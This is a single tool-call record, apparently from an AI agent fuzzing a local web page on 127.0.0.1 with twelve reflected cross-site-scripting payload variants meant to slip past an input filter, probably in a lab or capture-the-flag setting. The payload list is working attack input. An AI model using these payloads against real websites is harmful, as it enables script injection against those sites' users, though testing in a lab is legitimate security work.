# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"fuzztag":true,"max-body-size":4096,"max-requests":12,"url":"http://127.0.0.1:33079/page{{params(q)}}","variables":{"q":["?name=\u003cimg/src=x/onerror=alert('XSS')\u003e","?name=\u003cimg src=x onerror=\"alert('XSS')\"\u003e","?name=%3Csvg/onload=alert('XSS')%3E","?name=\u003cstyle\u003e@import'//a';\u003c/style\u003e","?name=\u003ciframe src=javascript:alert('XSS')\u003e","?name=\u003cdetails open ontoggle=alert('XSS')\u003e","?name=\u003cbody onload=alert('XSS')\u003e","?name=\u003cvideo\u003e\u003csource onerror=alert('XSS')\u003e","?name=\u003cmath\u003e\u003cmtext\u003e\u003c/mtext\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e\u003c/math\u003e","?name=\u003ca href=javascript:alert('XSS')\u003ec\u003c/a\u003e","?name=\u003cform action=javascript:alert('XSS')\u003e\u003cinput type=submit\u003e","?name=\u003cobject data=javascript:alert('XSS')\u003e"]}},"identifier":"probe_filter_variants"}
```

